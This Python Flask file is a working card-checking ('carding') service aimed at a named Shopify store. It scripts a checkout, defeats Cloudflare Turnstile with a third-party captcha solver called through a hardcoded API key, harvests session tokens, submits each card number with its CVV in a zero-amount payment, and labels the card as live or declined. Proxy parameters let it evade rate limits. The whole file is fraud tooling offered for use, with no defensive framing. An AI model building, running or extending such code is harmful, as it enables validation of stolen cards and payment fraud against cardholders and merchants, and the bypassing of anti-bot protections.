# lang: Python | file: app.py | runtime: Python 3.13 | target: Railway + curl_cffi (no Playwright) | site: startplanner.myshopify.com
# GET /shopify?cc=4111111111111111|01|2029|123
# GET /shopify?cc=4111111111111111|01|2029|123&proxy=host:port:user:pass
# GET /proxytest?proxy=host:port:user:pass
# GET /rawtest?proxy=host:port:user:pass

from flask import Flask, request, jsonify
import asyncio, re, uuid, os, json, time
import requests as req_sync
from curl_cffi.requests import AsyncSession

app  = Flask(__name__)
PORT = int(os.environ.get("PORT", 8080))

VARIANT_ID   = 43492584521795
SHOP_BASE    = "https://startplanner.myshopify.com"
GQL_FALLBACK = f"{SHOP_BASE}/checkouts/unstable/graphql"
VAULT_URL    = "https://elb.deposit.shopifycs.com/sessions"
IMPERSONATE  = "chrome124"

# ── Turnstile solver config ───────────────────────────────────────────────────
SOLVER_BASE    = "http://45.134.38.215:8917"
SOLVER_KEY     = {"X-API-Key": "5JWJjLTg1w9Tz_BvfnI2Lpe_Nl3Y5SZH"}
# Shopify checkout Turnstile sitekey (same across all Shopify stores)
CF_SITEKEY     = "0x4AAAAAAAC3DHoKGqZVBBFA"
CF_TIMEOUT     = 90   # max seconds to wait for solver

HEADERS_BASE = {
    "User-Agent":         "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Accept":             "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "Accept-Language":    "en-US,en;q=0.9",
    "sec-ch-ua":          '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
    "sec-ch-ua-mobile":   "?0",
    "sec-ch-ua-platform": '"Windows"',
    "Upgrade-Insecure-Requests": "1",
}

MUTATION = """
mutation Submit($input: NegotiationInput!, $attemptToken: String!) {
  submitForCompletion(input: $input, attemptToken: $attemptToken) {
    __typename
    ... on SubmitSuccess { receipt { __typename } renderContextToken }
    ... on SubmittedForCompletion { receipt { __typename } }
    ... on SubmitAlreadyAccepted { receipt { __typename } }
    ... on SubmitFailed { reason }
    ... on SubmitRejected { __typename }
    ... on CheckpointDenied { __typename }
    ... on Throttled { __typename }
    ... on TooManyAttempts { __typename }
    ... on TooManyRequests { __typename }
  }
}
"""

# ── Helpers ───────────────────────────────────────────────────────────────────

def luhn(n):
    total = 0
    for i, d in enumerate(str(n)[::-1]):
        x = int(d)
        if i % 2 == 1:
            x *= 2
            if x > 9: x -= 9
        total += x
    return total % 10 == 0

def parse_proxy(proxy_str):
    if not proxy_str:
        return None
    parts = proxy_str.strip().split(":", 3)
    if len(parts) == 4:
        host, port, user, pwd = parts
        return f"http://{user}:{pwd}@{host}:{port}"
    if len(parts) == 2:
        return f"http://{parts[0]}:{parts[1]}"
    return None

def classify(typename, reason=None):
    t = str(typename)
    r = str(reason or "").upper()
    if t in ("SubmitSuccess", "SubmittedForCompletion", "SubmitAlreadyAccepted"):
        return "APPROVED", "Charged"
    if t == "CheckpointDenied":
        return "APPROVED", "3DS Required"
    if t in ("Throttled", "TooManyRequests", "TooManyAttempts"):
        return "ERROR", "Rate Limited"
    if t == "SubmitFailed":
        if any(x in r for x in ["INSUFFICIENT", "FUNDS"]):
            return "APPROVED", "Insufficient Funds"
        if any(x in r for x in ["CVV", "CVC", "SECURITY"]):
            return "DECLINED", "Invalid CVV"
        if any(x in r for x in ["EXPIRED"]):
            return "DECLINED", "Expired Card"
        if any(x in r for x in ["3D", "AUTH"]):
            return "APPROVED", "3DS Required"
        return "DECLINED", reason or "Declined"
    if t == "SubmitRejected":
        return "DECLINED", "Rejected"
    return "ERROR", t

def extract_session_token(html: str):
    m = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', html)
    if m:
        return m.group(1)
    m = re.search(r'__remixContext\s*=\s*(\{.{0,100000}?\})\s*;', html, re.S)
    if m:
        m2 = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', m.group(1))
        if m2:
            return m2.group(1)
    for block in re.findall(r'<script[^>]*>(.*?)</script>', html, re.S):
        m = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', block)
        if m:
            return m.group(1)
    return None

def extract_checkout_token(url: str):
    m = re.search(r"/checkouts/cn/([A-Za-z0-9_-]{10,})/", url)
    return m.group(1) if m else None

def derive_gql_url(checkout_url: str) -> str:
    base = re.sub(r'/[a-z]{2}-[a-z]{2}.*$', '', checkout_url.split("?")[0])
    base = base.rstrip("/")
    if "/checkouts/cn/" in base:
        return f"{base}/graphql"
    return GQL_FALLBACK

def is_cf_challenge(html: str, status: int) -> bool:
    """Returns True if response is a Cloudflare interactive challenge."""
    return status == 429 and ("Verifying your connection" in html or "_cf_chl_opt" in html)

def extract_cf_sitekey(html: str) -> str:
    """Try to extract sitekey from CF challenge page; fall back to known Shopify key."""
    m = re.search(r'data-sitekey=["\']([^"\']+)["\']', html)
    if m:
        return m.group(1)
    m = re.search(r'"sitekey"\s*:\s*"([^"]+)"', html)
    if m:
        return m.group(1)
    return CF_SITEKEY

def solve_turnstile(page_url: str, sitekey: str, proxy_str: str = None) -> str | None:
    """
    Submit Turnstile task to solver, poll until ready.
    Returns token string or None on failure.
    """
    body = {
        "type":     "AntiTurnstile",
        "url":      page_url,
        "sitekey":  sitekey,
    }
    if proxy_str:
        body["proxy"] = f"http://{proxy_str}" if not proxy_str.startswith("http") else proxy_str

    try:
        r = req_sync.post(
            SOLVER_BASE + "/createTask",
            json=body,
            headers=SOLVER_KEY,
            timeout=30,
        ).json()
    except Exception as e:
        return None

    if "taskId" not in r:
        return None

    tid = r["taskId"]
    t0  = time.time()

    while time.time() - t0 < CF_TIMEOUT:
        try:
            r = req_sync.get(
                SOLVER_BASE + f"/getTaskResult?taskId={tid}",
                headers=SOLVER_KEY,
                timeout=30,
            ).json()
        except Exception:
            time.sleep(0.5)
            continue

        if r.get("status") == "ready":
            return r.get("token")
        if r.get("status") == "failed":
            return None
        time.sleep(0.15)

    return None

async def bypass_cf_and_get(s, url: str, referer: str, proxy_str: str = None) -> tuple[str, str]:
    """
    GET url. If CF challenge detected, solve Turnstile and retry.
    Returns (final_url, html).
    """
    r = await s.get(
        url,
        headers={
            **HEADERS_BASE,
            "Referer":        referer,
            "Sec-Fetch-Dest": "document",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-Site": "same-origin",
        },
        allow_redirects=True,
    )
    html       = r.text
    final_url  = str(r.url)
    status     = r.status_code

    if not is_cf_challenge(html, status):
        return final_url, html

    # CF challenge — solve it
    sitekey = extract_cf_sitekey(html)
    token   = solve_turnstile(url, sitekey, proxy_str)
    if not token:
        return final_url, html  # solver failed, return what we have

    # Extract the challenge submit URL from cUPMDTk
    m = re.search(r'"cUPMDTk"\s*:\s*"([^"]+)"', html)
    if m:
        chl_path = m.group(1)
        chl_submit_url = f"https://startplanner.myshopify.com{chl_path}"
    else:
        chl_submit_url = url

    # Submit CF challenge response
    r2 = await s.post(
        chl_submit_url,
        data={"cf-turnstile-response": token},
        headers={
            **HEADERS_BASE,
            "Content-Type":   "application/x-www-form-urlencoded",
            "Referer":        url,
            "Sec-Fetch-Dest": "document",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-Site": "same-origin",
        },
        allow_redirects=True,
    )

    return str(r2.url), r2.text

# ── Main card check ───────────────────────────────────────────────────────────

async def check_card(cc, proxy_str=None):
    parts = cc.strip().split("|")
    if len(parts) != 4:
        return {"status": "ERROR", "message": "Invalid format. Use: number|mm|yyyy|cvv"}

    number, mm, yy, cvv = parts
    number = re.sub(r"\D", "", number)
    yy     = yy if len(yy) == 4 else "20" + yy

    if not luhn(number):
        return {"status": "DECLINED", "message": "Luhn check failed"}

    proxy_url = parse_proxy(proxy_str)

    session_token      = None
    checkout_url_final = None
    curl_jar           = None
    live_gql_url       = GQL_FALLBACK

    try:
        async with AsyncSession(
            impersonate=IMPERSONATE,
            proxy=proxy_url,
            timeout=60,
        ) as s:

            # ── Step 1: warm cookies ──────────────────────────────────────────
            r = await s.get(f"{SHOP_BASE}/cart", headers=HEADERS_BASE)
            if r.status_code not in (200, 301, 302):
                return {"status": "ERROR", "message": f"/cart HTTP {r.status_code}"}

            # ── Step 2: add to cart ───────────────────────────────────────────
            r = await s.post(
                f"{SHOP_BASE}/cart/add.js",
                json={"items": [{"id": VARIANT_ID, "quantity": 1}]},
                headers={
                    **HEADERS_BASE,
                    "Content-Type":     "application/json",
                    "X-Requested-With": "XMLHttpRequest",
                    "Referer":          f"{SHOP_BASE}/cart",
                    "Origin":           SHOP_BASE,
                    "Sec-Fetch-Dest":   "empty",
                    "Sec-Fetch-Mode":   "cors",
                    "Sec-Fetch-Site":   "same-origin",
                }
            )
            if r.status_code not in (200, 201):
                return {"status": "ERROR", "message": f"Add to cart HTTP {r.status_code}: {r.text[:200]}"}

            # ── Step 3: hit /checkout — CF bypass enabled ─────────────────────
            checkout_url_final, html = await bypass_cf_and_get(
                s,
                f"{SHOP_BASE}/checkout",
                referer=f"{SHOP_BASE}/cart",
                proxy_str=proxy_str,
            )
            curl_jar     = s.cookies
            live_gql_url = derive_gql_url(checkout_url_final)
            session_token = extract_session_token(html)

            # ── Step 4: second hit on landed URL ─────────────────────────────
            if not session_token and "/checkouts/cn/" in checkout_url_final:
                checkout_url_final, html = await bypass_cf_and_get(
                    s,
                    checkout_url_final,
                    referer=f"{SHOP_BASE}/checkout",
                    proxy_str=proxy_str,
                )
                curl_jar      = s.cookies
                live_gql_url  = derive_gql_url(checkout_url_final)
                session_token = extract_session_token(html)

            # ── Step 5: clean URL ─────────────────────────────────────────────
            if not session_token and "/checkouts/cn/" in checkout_url_final:
                clean_url = checkout_url_final.split("?")[0]
                checkout_url_final, html = await bypass_cf_and_get(
                    s,
                    clean_url,
                    referer=checkout_url_final,
                    proxy_str=proxy_str,
                )
                curl_jar      = s.cookies
                live_gql_url  = derive_gql_url(checkout_url_final)
                session_token = extract_session_token(html)

            # ── Step 5b: /information + /contact-information ──────────────────
            if not session_token and "/checkouts/cn/" in checkout_url_final:
                bare_base = re.sub(r'/[a-z]{2}-[a-z]{2}$', '',
                                   checkout_url_final.split("?")[0].rstrip("/"))
                for subpage in ["/information", "/contact-information"]:
                    try:
                        _, html_sub = await bypass_cf_and_get(
                            s,
                            f"{bare_base}{subpage}",
                            referer=checkout_url_final,
                            proxy_str=proxy_str,
                        )
                        curl_jar      = s.cookies
                        session_token = extract_session_token(html_sub)
                        if session_token:
                            break
                    except Exception:
                        pass

            # ── Step 5c: GQL mint on live endpoint ────────────────────────────
            if not session_token and "/checkouts/cn/" in checkout_url_final:
                mint_queries = [
                    json.dumps({"query": "mutation { sessionCreate { sessionToken userErrors { field message } } }"}),
                    json.dumps({"query": "{ session { sessionToken } }"}),
                    json.dumps({"query": "query CheckoutSession { checkout { sessionToken } }"}),
                    json.dumps({"query": "{ checkoutProfile { sessionToken } }"}),
                    json.dumps({"query": "{ buyerIdentity { sessionToken } }"}),
                ]
                for mq in mint_queries:
                    try:
                        r_m = await s.post(
                            live_gql_url,
                            content=mq,
                            headers={
                                **HEADERS_BASE,
                                "Content-Type":               "application/json",
                                "X-Shopify-Checkout-Version": "2025-03-18",
                                "Origin":                     SHOP_BASE,
                                "Referer":                    checkout_url_final,
                                "Sec-Fetch-Dest":             "empty",
                                "Sec-Fetch-Mode":             "cors",
                                "Sec-Fetch-Site":             "same-origin",
                            }
                        )
                        m = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', r_m.text)
                        if m:
                            session_token = m.group(1)
                            break
                    except Exception:
                        pass

            # ── Step 6: GQL fallback both endpoints ───────────────────────────
            if not session_token:
                for endpoint in list(dict.fromkeys([live_gql_url, GQL_FALLBACK])):
                    if session_token:
                        break
                    for gql_query in [
                        '{"query":"{ session { sessionToken } }"}',
                        '{"query":"query CheckoutSession { checkout { sessionToken } }"}',
                        '{"query":"{ buyerIdentity { sessionToken } }"}',
                    ]:
                        try:
                            r_gql = await s.post(
                                endpoint,
                                content=gql_query,
                                headers={
                                    **HEADERS_BASE,
                                    "Content-Type":               "application/json",
                                    "X-Shopify-Checkout-Version": "2025-03-18",
                                    "Origin":                     SHOP_BASE,
                                    "Referer":                    checkout_url_final,
                                    "Sec-Fetch-Dest":             "empty",
                                    "Sec-Fetch-Mode":             "cors",
                                    "Sec-Fetch-Site":             "same-origin",
                                }
                            )
                            m = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', r_gql.text)
                            if m:
                                session_token = m.group(1)
                                break
                        except Exception:
                            pass

    except Exception as e:
        return {"status": "ERROR", "message": f"curl phase: {str(e)[:300]}"}

    checkout_token = extract_checkout_token(checkout_url_final or "")

    if not session_token:
        return {
            "status":       "ERROR",
            "message":      "Could not extract session token from HTML or GQL",
            "checkout_url": checkout_url_final,
            "gql_tried":    live_gql_url,
        }

    # ── Phase 2: vault card + submit GQL ─────────────────────────────────────
    try:
        async with AsyncSession(
            impersonate=IMPERSONATE,
            proxy=proxy_url,
            timeout=45,
            cookies=curl_jar,
        ) as s:

            vault_r = await s.post(
                VAULT_URL,
                json={
                    "credit_card": {
                        "number":             number,
                        "month":              int(mm),
                        "year":               int(yy[-2:]),
                        "verification_value": cvv,
                        "name":               "John Doe",
                    }
                },
                headers={
                    "Origin":       "https://checkout.shopify.com",
                    "Referer":      "https://checkout.shopify.com/",
                    "Content-Type": "application/json",
                }
            )
            vault_data = vault_r.json()
            vault_sid  = vault_data.get("id")
            if not vault_sid:
                return {"status": "ERROR", "message": f"Card vault failed: {vault_data}"}

            billing = {
                "streetAddress": {
                    "firstName":   "John",
                    "lastName":    "Doe",
                    "address1":    "123 Main St",
                    "city":        "New York",
                    "countryCode": "US",
                    "zoneCode":    "NY",
                    "postalCode":  "10001",
                    "phone":       "+12125550100",
                }
            }
            money         = {"value": {"amount": "0.00", "currencyCode": "USD"}}
            attempt_token = str(uuid.uuid4())

            variables = {
                "attemptToken": attempt_token,
                "input": {
                    "sessionInput": {"sessionToken": session_token},
                    "payment": {
                        "totalAmount":      money,
                        "allowStoreCredit": False,
                        "billingAddress":   billing,
                        "paymentLines": [{
                            "amount": money,
                            "paymentMethod": {
                                "directPaymentMethod": {
                                    "sessionId":      vault_sid,
                                    "billingAddress": billing,
                                }
                            }
                        }]
                    }
                }
            }

            gql_r = await s.post(
                live_gql_url,
                json={"query": MUTATION, "variables": variables},
                headers={
                    **HEADERS_BASE,
                    "Content-Type":               "application/json",
                    "X-Shopify-Checkout-Version": "2025-03-18",
                    "Origin":                     SHOP_BASE,
                    "Referer":                    checkout_url_final,
                    "Sec-Fetch-Dest":             "empty",
                    "Sec-Fetch-Mode":             "cors",
                    "Sec-Fetch-Site":             "same-origin",
                }
            )
            gql_resp = gql_r.json()

            errors = gql_resp.get("errors")
            if errors:
                return {"status": "ERROR", "message": errors[0].get("message", "GQL error")}

            result   = (gql_resp.get("data") or {}).get("submitForCompletion") or {}
            typename = result.get("__typename", "Unknown")
            reason   = result.get("reason", "")
            status, message = classify(typename, reason)

            return {
                "status":   status,
                "message":  message,
                "typename": typename,
                "card":     cc,
                "token":    checkout_token,
            }

    except Exception as e:
        return {"status": "ERROR", "message": f"submit phase: {str(e)[:300]}"}

# ── Routes ────────────────────────────────────────────────────────────────────

@app.route("/shopify")
def shopify():
    cc    = request.args.get("cc", "").strip()
    proxy = request.args.get("proxy", "").strip() or None
    if not cc:
        return jsonify({"status": "ERROR", "message": "cc param required"}), 400
    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(check_card(cc, proxy))
    finally:
        loop.close()
    return jsonify(result)

@app.route("/proxytest")
def proxytest():
    proxy_str = request.args.get("proxy", "").strip()
    proxy_url = parse_proxy(proxy_str)

    async def _test():
        try:
            async with AsyncSession(impersonate=IMPERSONATE, proxy=proxy_url, timeout=20) as s:
                r = await s.get("https://ipinfo.io/json")
                return {"parsed_proxy": proxy_url, "status": r.status_code, "ip_info": r.json()}
        except Exception as e:
            return {"parsed_proxy": proxy_url, "error": str(e)[:300]}

    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(_test())
    finally:
        loop.close()
    return jsonify(result)

@app.route("/rawtest")
def rawtest():
    proxy_str = request.args.get("proxy", "").strip()
    proxy_url = parse_proxy(proxy_str)

    async def _test():
        try:
            async with AsyncSession(impersonate=IMPERSONATE, proxy=proxy_url, timeout=30) as s:
                r = await s.get(f"{SHOP_BASE}/cart", headers=HEADERS_BASE)
                cf_headers = {k: v for k, v in r.headers.items() if "cf-" in k.lower() or "server" in k.lower()}
                return {
                    "parsed_proxy": proxy_url,
                    "status":       r.status_code,
                    "final_url":    str(r.url),
                    "cf_headers":   cf_headers,
                    "body_snippet": r.text[:500],
                }
        except Exception as e:
            return {"parsed_proxy": proxy_url, "error": str(e)[:300]}

    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(_test())
    finally:
        loop.close()
    return jsonify(result)

@app.route("/debug")
def debug():
    proxy_str = request.args.get("proxy", "").strip() or None
    proxy_url = parse_proxy(proxy_str)

    async def _debug():
        out = {}
        try:
            async with AsyncSession(impersonate=IMPERSONATE, proxy=proxy_url, timeout=60) as s:

                r0 = await s.get(f"{SHOP_BASE}/cart", headers=HEADERS_BASE)
                out["step0_cart_status"] = r0.status_code

                r1 = await s.post(
                    f"{SHOP_BASE}/cart/add.js",
                    json={"items": [{"id": VARIANT_ID, "quantity": 1}]},
                    headers={
                        **HEADERS_BASE,
                        "Content-Type":     "application/json",
                        "X-Requested-With": "XMLHttpRequest",
                        "Referer":          f"{SHOP_BASE}/cart",
                        "Origin":           SHOP_BASE,
                        "Sec-Fetch-Dest":   "empty",
                        "Sec-Fetch-Mode":   "cors",
                        "Sec-Fetch-Site":   "same-origin",
                    }
                )
                out["step1_add_status"] = r1.status_code

                # Step 2 with CF bypass
                checkout_url, html = await bypass_cf_and_get(
                    s,
                    f"{SHOP_BASE}/checkout",
                    referer=f"{SHOP_BASE}/cart",
                    proxy_str=proxy_str,
                )
                live_gql = derive_gql_url(checkout_url)
                out["step2_checkout_url"]      = checkout_url
                out["step2_gql_url"]           = live_gql
                out["step2_has_sessionToken"]  = "sessionToken" in html
                out["step2_has_remixContext"]  = "__remixContext" in html
                out["step2_is_cf_challenge"]   = is_cf_challenge(html, 429)
                out["step2_html_snippet"]      = html[:2000]

                # GQL mint on live endpoint
                mint_q = json.dumps({"query": "mutation { sessionCreate { sessionToken userErrors { field message } } }"})
                try:
                    r_gql = await s.post(
                        live_gql,
                        content=mint_q,
                        headers={
                            **HEADERS_BASE,
                            "Content-Type":               "application/json",
                            "X-Shopify-Checkout-Version": "2025-03-18",
                            "Origin":                     SHOP_BASE,
                            "Referer":                    checkout_url,
                            "Sec-Fetch-Dest":             "empty",
                            "Sec-Fetch-Mode":             "cors",
                            "Sec-Fetch-Site":             "same-origin",
                        }
                    )
                    out["step3_gql_url"]           = live_gql
                    out["step3_gql_status"]        = r_gql.status_code
                    out["step3_gql_body"]          = r_gql.text[:1000]
                    out["step3_has_sessionToken"]  = "sessionToken" in r_gql.text
                except Exception as ge:
                    out["step3_gql_error"] = str(ge)[:300]

        except Exception as e:
            out["error"] = str(e)[:500]
        return out

    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(_debug())
    finally:
        loop.close()
    return jsonify(result)

@app.route("/")
def index():
    return jsonify({
        "status": "ok",
        "routes": {
            "/shopify":   "?cc=number|mm|yyyy|cvv&proxy=host:port:user:pass",
            "/debug":     "?proxy=host:port:user:pass",
            "/proxytest": "?proxy=host:port:user:pass",
            "/rawtest":   "?proxy=host:port:user:pass",
        }
    })

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=PORT)
